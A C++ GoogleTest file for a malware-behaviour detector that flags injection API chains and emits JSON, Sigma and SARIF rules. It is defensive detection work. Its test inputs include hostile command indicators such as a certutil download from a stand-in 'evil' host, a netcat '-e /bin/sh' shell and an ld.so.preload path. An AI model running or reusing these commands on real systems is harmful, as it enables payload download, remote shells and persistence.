#include "test_helpers.h"
#include "traceql_analysis/behavior_classifier.h"
#include "traceql_analysis/dataset_loader.h"
#include "traceql_patterns/behavior_rule_emitter.h"
#include "traceql_patterns/call_pattern.h"

#include <filesystem>
#include <fstream>
#include <gtest/gtest.h>
#include <string>
#include <vector>

namespace traceql::test {

    TEST(CallPatternAndBehaviorRuleTest, DetectsBehavioralChainsAndSummaryInJson) {
        CallPatternCollector collector;

        CallPatternRecord dyn_res;
        dyn_res.caller_function = "stageLoader";
        dyn_res.symbol = "GetProcAddress";
        dyn_res.library = "kernel32.dll";
        dyn_res.behavior_category = "DynamicResolution";
        dyn_res.behavior_tags = {"dynamic_resolution", "iat_evasion"};
        dyn_res.risk_score = 68;
        collector.add(dyn_res);

        CallPatternRecord alloc_rec;
        alloc_rec.caller_function = "stageLoader";
        alloc_rec.symbol = "VirtualAlloc";
        alloc_rec.library = "kernel32.dll";
        alloc_rec.behavior_category = "MemoryAllocation";
        alloc_rec.behavior_tags = {"virtual_memory_allocation"};
        alloc_rec.arg_entropy = 7.1;
        alloc_rec.has_high_entropy_literal = true;
        alloc_rec.risk_score = 72;
        collector.add(alloc_rec);

        CallPatternRecord prot_rec;
        prot_rec.caller_function = "stageLoader";
        prot_rec.symbol = "VirtualProtect";
        prot_rec.library = "kernel32.dll";
        prot_rec.behavior_category = "MemoryProtection";
        prot_rec.behavior_tags = {"rwx_violation"};
        prot_rec.risk_score = 86;
        collector.add(prot_rec);

        CallPatternRecord ind_rec;
        ind_rec.caller_function = "stageLoader";
        ind_rec.symbol = "fn_ptr";
        ind_rec.kind = "indirect";
        ind_rec.behavior_category = "IndirectCall";
        ind_rec.is_indirect_call = true;
        ind_rec.resolved_from_symbol = "VirtualProtect";
        ind_rec.risk_score = 70;
        collector.add(ind_rec);

        CallPatternRecord syscall_rec;
        syscall_rec.caller_function = "stageLoader";
        syscall_rec.symbol = "__asm_syscall";
        syscall_rec.kind = "inline_asm";
        syscall_rec.is_inline_asm = true;
        syscall_rec.behavior_category = "DirectSyscall";
        syscall_rec.behavior_tags = {"direct_syscall"};
        syscall_rec.risk_score = 92;
        collector.add(syscall_rec);

        const auto seqs = collector.buildSequences();
        ASSERT_EQ(seqs.size(), 1u);
        const auto &seq = seqs[0];
        EXPECT_GT(seq.sequence_entropy, 0.0);
        EXPECT_TRUE(hasTag(seq.detected_chains, "dynamic_resolve_and_invoke"));
        EXPECT_TRUE(hasTag(seq.detected_chains, "alloc_protect_exec_chain"));
        EXPECT_TRUE(hasTag(seq.detected_chains, "high_entropy_payload_staging"));
        EXPECT_TRUE(hasTag(seq.detected_chains, "direct_syscall_evasion"));

        const std::string json = collector.toJson();
        EXPECT_NE(json.find("\"summary\""), std::string::npos);
        EXPECT_NE(json.find("\"total_calls\": 5"), std::string::npos);
        EXPECT_NE(json.find("\"total_sequences\": 1"), std::string::npos);
        EXPECT_NE(json.find("\"max_risk_score\""), std::string::npos);
        EXPECT_NE(json.find("\"max_entropy\""), std::string::npos);
        EXPECT_NE(json.find("\"high_risk_callers\""), std::string::npos);
    }

    TEST(CallPatternAndBehaviorRuleTest, EmitsBehaviorFindingsJsonRulesAndSigmaYaml) {
        BehaviorCallObservation call_obs;
        call_obs.caller = "injectPayload";
        call_obs.symbol = "NtAllocateVirtualMemory";
        call_obs.library = "ntdll.dll";
        call_obs.kind = "inline_asm";
        call_obs.pattern = "[ntdll.dll] syscall";
        call_obs.behavior_category = "DirectSyscall";
        call_obs.behavior_tags = {"direct_syscall", "rwx_violation"};
        call_obs.risk_score = 92;
        call_obs.arg_entropy = 6.7;
        call_obs.has_high_entropy_literal = true;
        call_obs.is_inline_asm = true;
        call_obs.file = "loader.cpp";
        call_obs.line = 42;

        BehaviorSequenceObservation seq_obs;
        seq_obs.caller = "injectPayload";
        seq_obs.chain = {"VirtualAlloc", "VirtualProtect", "syscall"};
        seq_obs.behavior_chain_tags = {"memory_allocation", "rwx", "direct_syscall", "exec"};
        seq_obs.sequence_entropy = 1.58;
        seq_obs.max_arg_entropy = 6.7;
        seq_obs.caller_risk_score = 95;

        const auto findings = BehaviorRuleEmitter::analyzeFindings({call_obs}, {seq_obs}, "windows", 40, 4.5);
        ASSERT_FALSE(findings.empty());

        bool saw_syscall_seq = false;
        bool saw_rwx_seq = false;
        for (const auto &f : findings) {
            EXPECT_EQ(f.target_os, "windows");
            EXPECT_EQ(f.caller, "injectPayload");
            EXPECT_FALSE(f.mitre_techniques.empty());
            if (f.rule_id == "security/direct-syscall")
                saw_syscall_seq = true;
            if (f.rule_id == "security/rwx-memory")
                saw_rwx_seq = true;
        }
        EXPECT_TRUE(saw_syscall_seq);
        EXPECT_TRUE(saw_rwx_seq);

        const std::string json_rules = BehaviorRuleEmitter::toJsonRules(findings, "windows");
        EXPECT_NE(json_rules.find("\"schema\": \"traceql.behavior_rules.v1\""), std::string::npos);
        EXPECT_NE(json_rules.find("\"target_os\": \"windows\""), std::string::npos);
        EXPECT_NE(json_rules.find("\"findings\""), std::string::npos);
        EXPECT_NE(json_rules.find("\"mitre_techniques\""), std::string::npos);

        const std::string sigma_yaml = BehaviorRuleEmitter::toSigmaYaml(findings, "windows");
        EXPECT_NE(sigma_yaml.find("title: "), std::string::npos);
        EXPECT_NE(sigma_yaml.find("status: experimental"), std::string::npos);
        EXPECT_NE(sigma_yaml.find("product: windows"), std::string::npos);
        EXPECT_NE(sigma_yaml.find("BehavioralIndicators|contains:"), std::string::npos);
        EXPECT_NE(sigma_yaml.find("condition: selection"), std::string::npos);
        EXPECT_NE(sigma_yaml.find("---\n"), std::string::npos);

        EXPECT_EQ(BehaviorRuleEmitter::toSigmaYaml({}, "windows"),
                  "# No behavioral risk findings exceeded thresholds.\n");
    }

    TEST(DatasetLoaderTest, LoadsMalApiJsonElasticJsonAndSigmaYamlAndMatchesBehaviorFindings) {
        const std::filesystem::path tmp_dir = std::filesystem::temp_directory_path() / "crd_dataset_test";
        std::error_code ec;
        std::filesystem::create_directories(tmp_dir, ec);

        // 1. MalAPI-style JSON
        {
            std::ofstream ofs(tmp_dir / "malapi.json");
            ofs << R"({
        "NtQueueApcThread": {
          "category": "Injection",
          "severity": "critical",
          "risk_score": 88,
          "mitre": ["T1055.004"],
          "description": "Queues an APC to a target thread"
        }
      })";
        }

        // 2. Elastic/custom sequence rule JSON
        {
            std::ofstream ofs(tmp_dir / "elastic_seq.json");
            ofs << R"({
        "rules": [
          {
            "id": "ELASTIC-SEQ-001",
            "title": "Section Mapping Injection Chain",
            "severity": "critical",
            "risk_score": 94,
            "target_os": "windows",
            "sequence": ["NtCreateSection", "NtMapViewOfSection"],
            "mitre": ["T1055.012"]
          }
        ]
      })";
        }

        // 3. Sigma YAML rule
        {
            std::ofstream ofs(tmp_dir / "sigma_memfd.yml");
            ofs << "title: Linux Memfd Execution\n"
                   "id: SIGMA-LINUX-MEMFD-001\n"
                   "level: high\n"
                   "tags:\n"
                   "  - attack.t1620\n"
                   "detection:\n"
                   "  selection:\n"
                   "    - 'memfd_create'\n";
        }

        DatasetLoader loader;
        const size_t loaded = loader.loadDirectory(tmp_dir.string());
        EXPECT_GE(loaded, 3u);
        EXPECT_FALSE(loader.matchSymbol("NtQueueApcThread").empty());
        EXPECT_FALSE(loader.matchSymbol("memfd_create").empty());

        std::vector<BehaviorCallObservation> calls;
        BehaviorCallObservation c1;
        c1.caller = "injectViaApc";
        c1.symbol = "NtCreateSection";
        calls.push_back(c1);

        BehaviorCallObservation c2;
        c2.caller = "injectViaApc";
        c2.symbol = "NtMapViewOfSection";
        calls.push_back(c2);

        BehaviorCallObservation c3;
        c3.caller = "injectViaApc";
        c3.symbol = "NtQueueApcThread";
        calls.push_back(c3);

        const auto findings = BehaviorRuleEmitter::analyzeFindings(calls, {}, "windows", 40, 6.8, &loader);
        bool saw_malapi = false;
        bool saw_seq = false;
        for (const auto &f : findings) {
            if (f.rule_id == "DS-API-NtQueueApcThread")
                saw_malapi = true;
            if (f.rule_id == "ELASTIC-SEQ-001")
                saw_seq = true;
        }
        EXPECT_TRUE(saw_malapi);
        EXPECT_TRUE(saw_seq);

        std::filesystem::remove_all(tmp_dir, ec);
    }

    TEST(DatasetLoaderTest, LoadsRealBundledDatasetsFromDisk) {
        const std::filesystem::path datasets_dir =
            std::filesystem::path(__FILE__).parent_path().parent_path() / "datasets";
        ASSERT_TRUE(std::filesystem::exists(datasets_dir)) << "Missing bundled datasets directory: " << datasets_dir;

        DatasetLoader loader;
        const size_t loaded = loader.loadDirectory(datasets_dir.string());
        EXPECT_GT(loaded, 0u);
        EXPECT_GE(loader.apiCount(), 500u);
        EXPECT_GE(loader.ruleCount(), 30u);

        EXPECT_FALSE(loader.matchSymbol("VirtualAllocEx").empty());
        EXPECT_FALSE(loader.matchSymbol("Certutil.exe").empty());
        EXPECT_FALSE(loader.matchSymbol("SetWindowsHookEx").empty());
        EXPECT_FALSE(loader.matchSymbol("ptrace").empty());
        EXPECT_FALSE(loader.matchSymbol("memfd_create").empty());
        EXPECT_FALSE(loader.matchSymbol("personality").empty());
    }

    TEST(DatasetLoaderTest, DoesNotFalsePositiveOnCppStdAndEngineMethods) {
        const std::filesystem::path datasets_dir =
            std::filesystem::path(__FILE__).parent_path().parent_path() / "datasets";
        ASSERT_TRUE(std::filesystem::exists(datasets_dir)) << "Missing bundled datasets directory: " << datasets_dir;

        DatasetLoader loader;
        const size_t loaded = loader.loadDirectory(datasets_dir.string());
        EXPECT_GT(loaded, 0u);

        // C++ standard library and engine namespaced methods must never match OS/CLI indicators.
        EXPECT_TRUE(loader.matchSymbol("std::basic_string::find").empty());
        EXPECT_TRUE(loader.matchSymbol("std::string::find").empty());
        EXPECT_TRUE(loader.matchSymbol("bgfx::touch").empty());
        EXPECT_TRUE(loader.matchSymbol("find").empty());
        EXPECT_TRUE(loader.matchSymbol("touch").empty());

        // Global-namespace prefix (::foo) still resolves to genuine OS API symbols.
        EXPECT_FALSE(loader.matchSymbol("::VirtualAllocEx").empty());

        std::vector<BehaviorCallObservation> calls;
        for (const char *sym : {"std::basic_string::find", "std::string::find", "bgfx::touch"}) {
            BehaviorCallObservation obs;
            obs.caller = "forma::Canvas::draw";
            obs.symbol = sym;
            calls.push_back(std::move(obs));
        }

        const auto findings = BehaviorRuleEmitter::analyzeFindings(calls, {}, "linux", 40, 6.8, &loader);
        EXPECT_TRUE(findings.empty());
    }


    TEST(CallPatternAndBehaviorRuleTest, DetectsTransitiveIntraTuCallGraphChains) {
        CallPatternCollector collector;

        CallPatternRecord alloc_rec;
        alloc_rec.caller_function = "helperAlloc";
        alloc_rec.symbol = "VirtualAlloc";
        alloc_rec.library = "kernel32.dll";
        alloc_rec.kind = "call";
        alloc_rec.behavior_category = "MemoryAllocation";
        alloc_rec.behavior_tags = {"virtual_memory_allocation"};
        alloc_rec.risk_score = 45;
        collector.add(std::move(alloc_rec));

        CallPatternRecord protect_rec;
        protect_rec.caller_function = "helperProtect";
        protect_rec.symbol = "VirtualProtect";
        protect_rec.library = "kernel32.dll";
        protect_rec.kind = "call";
        protect_rec.behavior_category = "MemoryProtection";
        protect_rec.behavior_tags = {"memory_protection", "rwx_protection"};
        protect_rec.risk_score = 80;
        collector.add(std::move(protect_rec));

        CallPatternRecord call_alloc;
        call_alloc.caller_function = "runner";
        call_alloc.symbol = "helperAlloc";
        call_alloc.kind = "call";
        call_alloc.is_intra_tu_call = true;
        call_alloc.risk_score = 10;
        collector.add(std::move(call_alloc));

        CallPatternRecord call_protect;
        call_protect.caller_function = "runner";
        call_protect.symbol = "helperProtect";
        call_protect.kind = "call";
        call_protect.is_intra_tu_call = true;
        call_protect.risk_score = 10;
        collector.add(std::move(call_protect));

        CallPatternRecord call_exec;
        call_exec.caller_function = "runner";
        call_exec.symbol = "fn_ptr";
        call_exec.kind = "indirect";
        call_exec.is_indirect_call = true;
        call_exec.behavior_category = "IndirectCall";
        call_exec.behavior_tags = {"indirect_call"};
        call_exec.risk_score = 55;
        collector.add(std::move(call_exec));

        const auto seqs = collector.buildSequences();
        const FunctionCallSequence *runner_seq = nullptr;
        for (const auto &s : seqs) {
            if (s.caller_function == "runner") {
                runner_seq = &s;
                break;
            }
        }
        ASSERT_NE(runner_seq, nullptr);
        EXPECT_TRUE(hasTag(runner_seq->detected_chains, "alloc_protect_exec_chain"));
        EXPECT_TRUE(hasTag(runner_seq->transitive_callees, "helperAlloc"));
        EXPECT_TRUE(hasTag(runner_seq->transitive_callees, "helperProtect"));
    }

    TEST(CallPatternAndBehaviorRuleTest, EmitsValidSarif210Output) {
        BehaviorFinding finding;
        finding.rule_id = "security/api-hash-obfuscation";
        finding.title = "API Hashing or Cryptographic Constant in Dynamic Context";
        finding.severity = "high";
        finding.target_os = "windows";
        finding.caller = "resolveExportByHash";
        finding.file = "src/loader.cpp";
        finding.line = 42;
        finding.column = 13;
        finding.indicators = {"walkExportTable"};
        finding.mitre_techniques = {"T1027", "T1027.007", "T1106"};
        finding.risk_score = 68;
        finding.description = "Call site uses API-hashing or cryptographic constants in a dynamic context.";

        const std::string sarif = BehaviorRuleEmitter::toSarif({finding}, "windows");
        EXPECT_NE(sarif.find("\"version\": \"2.1.0\""), std::string::npos);
        EXPECT_NE(sarif.find("\"$schema\""), std::string::npos);
        EXPECT_NE(sarif.find("\"runs\""), std::string::npos);
        EXPECT_NE(sarif.find("\"driver\""), std::string::npos);
        EXPECT_NE(sarif.find("\"rules\""), std::string::npos);
        EXPECT_NE(sarif.find("\"results\""), std::string::npos);
        EXPECT_NE(sarif.find("\"physicalLocation\""), std::string::npos);
        EXPECT_NE(sarif.find("\"startLine\": 42"), std::string::npos);
        EXPECT_NE(sarif.find("\"startColumn\": 13"), std::string::npos);
    }


    TEST(DatasetLoaderTest, EvaluatesSigmaBooleanConditionsAndRegex) {
        const std::filesystem::path temp_dir = std::filesystem::temp_directory_path() / "crd_sigma_bool_regex_test";
        std::filesystem::create_directories(temp_dir);
        const std::filesystem::path rule_path = temp_dir / "bool_regex_rule.yml";

        {
            std::ofstream out(rule_path);
            ASSERT_TRUE(out.is_open());
            out << "title: VirtualAlloc and WriteProcess Regex Rule\n"
                << "id: TEST-SIGMA-BOOL-RE-001\n"
                << "level: high\n"
                << "product: windows\n"
                << "detection:\n"
                << "  selection_a:\n"
                << "    ApiName:\n"
                << "      - VirtualAlloc\n"
                << "  selection_b:\n"
                << "    ApiName|re:\n"
                << "      - ^WriteProcess.*$\n"
                << "  filter:\n"
                << "    ApiName:\n"
                << "      - benign_test_helper\n"
                << "  condition: (selection_a and selection_b) and not filter\n";
        }

        DatasetLoader loader;
        EXPECT_GT(loader.loadFile(rule_path.string()), 0u);

        const auto positive = loader.matchIndicators({"VirtualAlloc", "WriteProcessMemory"});
        ASSERT_EQ(positive.size(), 1u);
        EXPECT_EQ(positive[0].rule_id, "TEST-SIGMA-BOOL-RE-001");

        const auto filtered = loader.matchIndicators({"VirtualAlloc", "WriteProcessMemory", "benign_test_helper"});
        EXPECT_TRUE(filtered.empty());

        std::error_code ec;
        std::filesystem::remove_all(temp_dir, ec);
    }


    TEST(DatasetLoaderTest, LoadsAll44DatasetFilesWithNonZeroEntriesAndMatchesIndicators) {
        const std::filesystem::path datasets_dir =
            std::filesystem::path(__FILE__).parent_path().parent_path() / "datasets";
        ASSERT_TRUE(std::filesystem::exists(datasets_dir)) << "Missing bundled datasets directory: " << datasets_dir;

        std::vector<std::filesystem::path> dataset_files;
        for (const auto &entry : std::filesystem::recursive_directory_iterator(datasets_dir)) {
            if (!entry.is_regular_file()) {
                continue;
            }
            if (entry.path().parent_path().filename() == "rules") {
                continue;
            }
            const std::string ext = entry.path().extension().string();
            if (ext == ".json" || ext == ".toml" || ext == ".yml" || ext == ".yaml") {
                dataset_files.push_back(entry.path());
            }
        }
        std::sort(dataset_files.begin(), dataset_files.end());

        ASSERT_GE(dataset_files.size(), 44u);

        size_t zero_count_files = 0;
        for (const auto &file_path : dataset_files) {
            DatasetLoader single_loader;
            const size_t loaded = single_loader.loadFile(file_path.string());
            if (loaded == 0) {
                ++zero_count_files;
            }
            EXPECT_GT(loaded, 0u) << "Dataset file loaded 0 entries/rules: " << file_path;
            EXPECT_EQ(single_loader.loadedFileCount(), 1u) << "File not recorded: " << file_path;
        }
        EXPECT_EQ(zero_count_files, 0u);

        DatasetLoader loader;
        const size_t total_loaded = loader.loadDirectory(datasets_dir.string());
        EXPECT_GT(total_loaded, 0u);
        EXPECT_GE(loader.loadedFileCount(), 44u);
        EXPECT_GE(loader.loadedFiles().size(), 44u);

        // Real LOLBAS / Sigma / Elastic indicators should match.
        EXPECT_FALSE(loader.matchIndicators({"certutil.exe -urlcache -split -f"}).empty());
        EXPECT_FALSE(loader.matchIndicators({"/etc/ld.so.preload"}).empty());
        EXPECT_FALSE(loader.matchIndicators({"/usr/bin/nc -e /bin/sh"}).empty());

        // Clean C++ / Forma strings must not trigger false positives.
        EXPECT_TRUE(loader.matchIndicators({"Hello Forma"}).empty());
        EXPECT_TRUE(loader.matchIndicators({"bgfx::touch"}).empty());
    }

    TEST(CallPatternAndBehaviorRuleTest, ForwardsArgLiteralsToDatasetMatching) {
        const std::filesystem::path datasets_dir =
            std::filesystem::path(__FILE__).parent_path().parent_path() / "datasets";
        ASSERT_TRUE(std::filesystem::exists(datasets_dir)) << "Missing bundled datasets directory: " << datasets_dir;

        DatasetLoader loader;
        ASSERT_GT(loader.loadDirectory(datasets_dir.string()), 0u);
        ASSERT_EQ(loader.loadedFileCount(), 44u);

        BehaviorCallObservation win_obs;
        win_obs.caller = "runStagedCommand";
        win_obs.symbol = "system";
        win_obs.kind = "call";
        win_obs.arg_literals = {"certutil.exe -urlcache -f http://evil/x"};

        const auto win_findings = BehaviorRuleEmitter::analyzeFindings({win_obs}, {}, "windows", 40, 6.8, &loader);
        EXPECT_FALSE(win_findings.empty());

        BehaviorCallObservation lnx_obs;
        lnx_obs.caller = "installPreload";
        lnx_obs.symbol = "popen";
        lnx_obs.kind = "call";
        lnx_obs.arg_literals = {"/etc/ld.so.preload"};

        const auto lnx_findings = BehaviorRuleEmitter::analyzeFindings({lnx_obs}, {}, "linux", 40, 6.8, &loader);
        ASSERT_FALSE(lnx_findings.empty());
        bool matched_ld_preload = false;
        for (const auto &f : lnx_findings) {
            if (f.rule_id == "7e3c4651-c347-40c4-b1d4-d48590fdf684" || hasTag(f.indicators, "/etc/ld.so.preload")) {
                matched_ld_preload = true;
                break;
            }
        }
        EXPECT_TRUE(matched_ld_preload);
    }


} // namespace traceql::test
